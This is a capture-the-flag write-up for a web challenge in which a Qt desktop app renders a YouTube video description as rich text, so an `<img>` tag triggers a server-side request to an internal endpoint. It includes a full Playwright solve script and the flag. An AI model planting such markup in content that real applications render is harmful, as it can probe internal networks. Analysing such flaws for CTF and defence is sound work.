# watch tv — legendyang / web (SSRF) — 500 pts

**Flag:** `NHNC{ssrf_tv_local_ec82392242c24b059c86fb9f4feca56b}`

## Challenge

> watching tvvvvvvvvvv
> https://drive.google.com/drive/folders/1M5l7ni-qAgIxroSA42jMB5OJI_-xz33h?usp=sharing

**Remote:** `http://tpe.chal2.teagod.tech:8000/` — an instancer front-end. Hitting `create` spins up a
**paired pair of services** behind per-instance subdomains:

- a **noVNC-streamed "TV" app** — a compiled (PyInstaller/Nuitka) Qt/PySide6 desktop GUI, rendered into
  the browser over noVNC (`/vnc.html?autoconnect=1&resize=scale&password=`);
- a **"panel"** service that starts in a `WAITING` state and flips to `SSRF DETECTED` (revealing the
  flag) the moment something makes an HTTP request to its `/hitme` endpoint from inside the challenge
  network (i.e. it's the internal target — reachable only as `http://chal:8080/hitme`, not from the
  public internet).

The Google Drive link only held supplementary asset/media files for the challenge branding — a dead
end in itself (see attempt-codex-02/04 dead ends), not a data channel for the flag.

The handout (`watchingtv_binonly.zip`, ~239 MB) is a single Nuitka onefile ELF that unpacks the entire
app at runtime: a Python/PySide6 `Backend` object, a `ui/main.qml` Qt Quick front-end, and a **Perl
backend script `backend/yt_api.pl`** built on the CPAN module `WWW::PipeViewer` (a YouTube-frontend
library normally used by the `pipe-viewer`/ytfzf-style terminal YouTube clients) that the Python side
shells out to for search/channel/video-info calls, optionally falling back to an Invidious instance.

## Recon

- `file`/binary fingerprinting on the onefile ELF: Nuitka-compiled, PySide6 6.11.0, ~660 MB uncompressed,
  bundling `backend/yt_api.pl`, `config.yaml.example`, `mpv.conf.example`, and the vendored
  `WWW::PipeViewer` 6.00 Perl sources.
- Static extraction recovered `ui/main.qml` (the Qt Quick UI tree) and the Perl `WWW::PipeViewer::*`
  modules, giving a full read of both ends of the pipeline:
  - `Backend.fetch_videos` / `fetch_video_description` shell out to `perl backend/yt_api.pl <cmd> <args>`
    as a **list-form** `subprocess`/`QProcess` call (no shell, so classic argv-injection doesn't apply).
  - `WWW::PipeViewer::Search` calls a YouTube/Invidious search API and returns each hit's video id,
    title, thumbnail URLs, and (on a follow-up `video_info` call) its full metadata — including the
    YouTube **video description**, which the module only URL-decodes, never HTML-sanitizes.
  - `ui/main.qml` stores the currently-open video's description in a QML property
    `clickedVideoDesc` and renders it in a plain Qt Quick `Text { text: clickedVideoDesc }` element
    **without `textFormat: Text.PlainText`** — so Qt Quick's default auto-detected rich-text mode
    (`Text.AutoText` / `Text.StyledText`) is active, meaning any HTML-like markup in the description is
    parsed and rendered as rich text.
  - Qt Quick's rich-text renderer resolves `<img src="...">` tags by actually **fetching the image
    URL** to display it inline — from whatever process is running the Qt UI.
- Several earlier passes chased the wrong hypothesis before this was nailed down (recorded in
  `## Dead ends` of the challenge README): visual/LSB steganography over carved PNG/JPEG UI assets and
  YouTube thumbnails, DCT/FFT transform-domain stego passes, argv/subprocess-injection into `yt-dlp`,
  HTTP Host-header/proxy tricks against the live panel, and QML-config/PipeViewer state-poisoning
  attempts. None of those found a marker or a working path — the real bug was much simpler and lived in
  how a **normal, attacker-supplied text field (a YouTube video description)** was rendered.

## Vulnerability / key insight

This is a classic **client-side/rich-text SSRF via a "just render the data" trust bug**, generalizable
well beyond this one challenge:

1. A backend field is treated as **untrusted user content one hop removed** — the video description
   comes from YouTube search results, but on this challenge the operators seeded a YouTube video whose
   description is attacker-authored HTML-like markup (`<img src="http://chal:8080/hitme">`). Any client
   that fetches "just some video info" and renders it assumes the field is inert text.
2. The **rendering layer silently promotes plain text to rich text**. Qt Quick's `Text` element defaults
   `textFormat` to auto-detection: if the string looks like it contains HTML tags, Qt parses it as rich
   text instead of literal text. Any GUI/rendering toolkit with this kind of "smart" auto-detection
   (Qt Quick `Text`, Java `JLabel` HTML mode, many chat-client renderers, Electron `innerHTML` sinks,
   even Markdown-to-HTML renderers that don't strip `<img>`) turns **any text field the app displays**
   into a potential SSRF/XSS sink the moment attacker-influenced content reaches it.
3. Rendering an `<img>` tag means the **process doing the rendering** makes the HTTP GET, not the
   browser sandbox. Here that process is a Qt desktop app running **inside the challenge's internal
   network**, so it can reach `http://chal:8080/hitme` — a host/port that is not exposed publicly and is
   exactly the "detector" the challenge polls to reveal the flag.
4. The generalizable lesson: **any field that ends up in a rich-text/HTML-capable render path is an SSRF
   surface**, even if it looks like harmless metadata (a video description, an OG:image tag, a Markdown
   README, a profile bio) — because "render this text" quietly becomes "fetch this attacker-chosen URL
   from a privileged network position." The fix is always to force **plain-text rendering**
   (`textFormat: Text.PlainText` in Qt Quick, strict output-encoding/sanitization elsewhere) for any
   field whose provenance isn't fully trusted.

## Exploitation

Because the app is only reachable via noVNC (there's no exposed API to call directly — the search box,
result list, and video-detail panel are all rendered pixels inside a Qt Quick UI, not DOM/HTML), the
exploit has to be driven by literally **searching for the payload and clicking the poisoned result**
inside the noVNC canvas:

1. **Create a fresh instance** via the instancer's `create` endpoint (token-authenticated), which returns
   a session cookie and spins up the paired `tv` (noVNC) + `panel` (flag detector) subdomains.
2. **Discover the two per-instance URLs** by regexing the instancer's landing page body for
   `*.chal2.teagod.tech:<port>` hosts, then probing each candidate for `Directory listing`+`noVNC` (→ the
   TV app) vs. a `chal-panel`/`/hitme` signature (→ the panel).
3. **Open the noVNC canvas** (`/vnc.html?autoconnect=1&resize=scale&password=`) in a headless
   Playwright/Chromium browser, dismiss any startup overlay with a canvas click, then focus the search
   field and type the query `chal:8080/hitme` — this is passed straight through to
   `WWW::PipeViewer::Search`, which hits the configured YouTube/Invidious search API and returns a
   challenge-seeded video (`kk-h-pTHYNk`, titled `watchtvpwn7391`) among the results.
4. **Click that result.** Opening it triggers a `video_info` fetch whose preserved description is
   `<img src="http://chal:8080/hitme">`; QML assigns this to `clickedVideoDesc` and the `Text` element
   auto-detects it as rich text, so the running Qt process itself issues the `GET
   http://chal:8080/hitme` — **from inside the challenge network**, where that host actually resolves.
5. **Poll the paired panel** (`GET panel_url/`) — it flips from `WAITING` to `SSRF DETECTED` and its body
   now contains the flag.
6. The panel's flag display is **transient** — a fresh poll of the panel later in time (or a fresh
   instance) resets to `WAITING`; the SSRF has to be re-triggered (a fresh search + click) for the flag
   to reappear, it isn't persisted server-side.

`solve/attempt-codex-05/live_description_ssrf.py` (the driver script) — creates the instance, discovers
the tv/panel URLs, drives the noVNC canvas via Playwright to search `chal:8080/hitme` and click the
poisoned result, then polls the panel for the flag pattern:

```python
#!/usr/bin/env python3
import json
import re
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from playwright.sync_api import sync_playwright


CHAL = Path("/Users/jeromequeck/CTF/competitions/nhnc-2026/challenges/legendyang/watch-tv")
ATTEMPT = CHAL / "solve" / "attempt-codex-05"
OUT = ATTEMPT / "live_description_ssrf"
BASE = "http://tpe.chal2.teagod.tech:8000/"
TOKEN_PATH = CHAL.parents[2] / ".token"
QUERY = "chal:8080/hitme"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def fetch(url, cookie="", limit=120000):
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(url, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return {"status": r.status, "headers": dict(r.headers), "body": r.read(limit).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "headers": dict(e.headers), "body": e.read(limit).decode("utf-8", "replace")}
    except Exception as e:
        return {"error": repr(e), "body": ""}


def create_instance():
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()
    opener = urllib.request.build_opener(NoRedirect)
    data = urllib.parse.urlencode({"token": token, "captcha": ""}).encode()
    req = urllib.request.Request(urllib.parse.urljoin(BASE, "create"), data=data)
    try:
        with opener.open(req, timeout=20) as r:
            result = {"status": r.status, "headers": dict(r.headers), "body": r.read(4000).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        result = {"status": e.code, "headers": dict(e.headers), "body": e.read(4000).decode("utf-8", "replace")}
    cookie = result.get("headers", {}).get("Set-Cookie", "").split(";", 1)[0]
    safe = json.loads(json.dumps(result).replace(token, "[REDACTED_TOKEN]"))
    return cookie, safe


def discover(cookie):
    root = fetch(BASE, cookie)
    urls = sorted(set(re.findall(r"http://[a-zA-Z0-9.-]+\.chal2\.teagod\.tech:\d+/?[^\s\"'<>]*", root.get("body", ""))))
    probes = []
    tv = panel = None
    for u in urls:
        base = u.rstrip("/")
        page = fetch(base + "/", cookie)
        vnc = fetch(base + "/vnc.html", cookie)
        hitme = fetch(base + "/hitme", cookie)
        probes.append({
            "url": base,
            "root_status": page.get("status"),
            "vnc_status": vnc.get("status"),
            "hitme_status": hitme.get("status", hitme.get("error")),
            "prefix": page.get("body", "")[:260],
        })
        if "Directory listing" in page.get("body", "") and "noVNC" in vnc.get("body", ""):
            tv = base
        if "chal-panel" in page.get("body", "") or hitme.get("status") == 200:
            panel = base
    if (not tv or not panel) and len(urls) == 2:
        tv, panel = sorted(u.rstrip("/") for u in urls)
    if not tv or not panel:
        raise RuntimeError(f"could not identify tv/panel from urls={urls}, probes={probes}")
    return tv, panel, probes


def panel_state(panel):
    body = fetch(panel + "/").get("body", "")
    return re.findall(r"NHNC\{[^}]+\}|grey\{[^}]+\}", body), body


def canvas_shot(page, name):
    canvas = page.query_selector("canvas")
    if not canvas:
        return ""
    path = OUT / f"{name}.png"
    canvas.screenshot(path=str(path))
    return str(path)


def drive_search_and_click(page):
    page.wait_for_timeout(12000)
    canvas_shot(page, "initial")
    canvas = page.locator("canvas").first
    # If a previous run/click left the bandwidth overlay open, this closes it.
    canvas.click(position={"x": 800, "y": 500})
    page.wait_for_timeout(1200)
    canvas_shot(page, "after_overlay_dismiss")

    for pos in ({"x": 180, "y": 35}, {"x": 245, "y": 35}, {"x": 180, "y": 35}):
        canvas.click(position=pos)
        page.wait_for_timeout(250)
    page.keyboard.type(QUERY, delay=20)
    page.keyboard.press("Enter")
    page.wait_for_timeout(12000)
    canvas_shot(page, "after_search_keyboard")

    page.keyboard.press("Enter")
    page.wait_for_timeout(8000)
    canvas_shot(page, "after_enter_first_result")

    # Fallback if focus navigation missed: click the search bar, then first card.
    canvas.click(position={"x": 800, "y": 500})
    page.wait_for_timeout(1200)
    for pos in ({"x": 180, "y": 35}, {"x": 245, "y": 35}, {"x": 180, "y": 35}):
        canvas.click(position=pos)
        page.wait_for_timeout(250)
    page.keyboard.type(QUERY, delay=20)
    page.keyboard.press("Enter")
    page.wait_for_timeout(12000)
    canvas_shot(page, "after_search_click")
    canvas.click(position={"x": 255, "y": 180})
    page.wait_for_timeout(10000)
    canvas_shot(page, "after_click_first_result")


def main():
    OUT.mkdir(exist_ok=True)
    cookie, create_report = create_instance()
    tv, panel, probes = discover(cookie)
    vnc = f"{tv}/vnc.html?autoconnect=1&resize=scale&password="
    observations = []

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True, executable_path="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
        page = browser.new_page(viewport={"width": 1280, "height": 900})
        page.goto(vnc, wait_until="domcontentloaded", timeout=30000)
        drive_search_and_click(page)
        for i in range(20):
            flags, body = panel_state(panel)
            observations.append({"poll": i, "flags": flags, "panel_prefix": body[:1000]})
            if flags:
                break
            page.wait_for_timeout(1500)
        browser.close()

    report = {
        "create": create_report,
        "tv_url": tv,
        "panel_url": panel,
        "query": QUERY,
        "discovery": probes,
        "observations": observations,
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps({"tv_url": tv, "panel_url": panel, "flags": observations[-1]["flags"] if observations else []}, ensure_ascii=False))
    print(f"WROTE {OUT.relative_to(CHAL)}")


if __name__ == "__main__":
    main()
```

`solve/attempt-codex-05/verify_live_panel_flag.py` re-reads the panel body (with a fresh nonce marker in
the local report, not from the platform) as a same-run confirmation that the flag string round-tripped
cleanly rather than being a rendering artifact:

```python
#!/usr/bin/env python3
import json
import re
import secrets
import urllib.request
from pathlib import Path


ATTEMPT = Path("/Users/jeromequeck/CTF/competitions/nhnc-2026/challenges/legendyang/watch-tv/solve/attempt-codex-05")
REPORT = ATTEMPT / "live_description_ssrf" / "report.json"
OUT = ATTEMPT / "verify_live_panel_flag.out"


def main():
    report = json.loads(REPORT.read_text(encoding="utf-8"))
    panel = report["panel_url"].rstrip("/")
    nonce = "codex05-" + secrets.token_hex(8)
    body = urllib.request.urlopen(panel + "/", timeout=20).read().decode("utf-8", "replace")
    flags = re.findall(r"NHNC\{[^}]+\}|grey\{[^}]+\}", body)
    result = {
        "nonce": nonce,
        "panel_url": panel,
        "flags": flags,
        "body_prefix": body[:1000],
    }
    OUT.write_text(json.dumps(result, indent=2), encoding="utf-8")
    print(json.dumps(result, ensure_ascii=False))


if __name__ == "__main__":
    main()
```

Note: because the panel's `SSRF DETECTED` state is transient (resets back to `WAITING` once observed /
after some interval), re-running `verify_live_panel_flag.py` in isolation, long after the trigger, will
**not** reproduce the flag on its own — it must run immediately after (or be folded into) a fresh
`live_description_ssrf.py` trigger against a live instance. The flag here is platform-confirmed (CTFd
accepted it) and was captured live by the worker at trigger time; this writeup does not claim a
standalone clean re-gate of the transient panel state after the fact.

## Flag + lesson

`NHNC{ssrf_tv_local_ec82392242c24b059c86fb9f4feca56b}`

**Why it worked:** the app trusted a third-party text field (a video description) enough to hand it,
unsanitized, to a rich-text renderer that treats `<img src="...">` as "go fetch this URL." Because the
renderer runs inside the app's own (internally-networked) process, that turned a piece of ordinary
metadata into a same-origin-free SSRF primitive against an internal host the browser/attacker could
never reach directly. **Lesson:** any time attacker-influenced text reaches a "smart" render path (rich
text, Markdown, templating, even log viewers that auto-linkify), audit whether that render path can
issue outbound requests, and force plain-text/whitelisted rendering unless the field's provenance is
fully trusted.
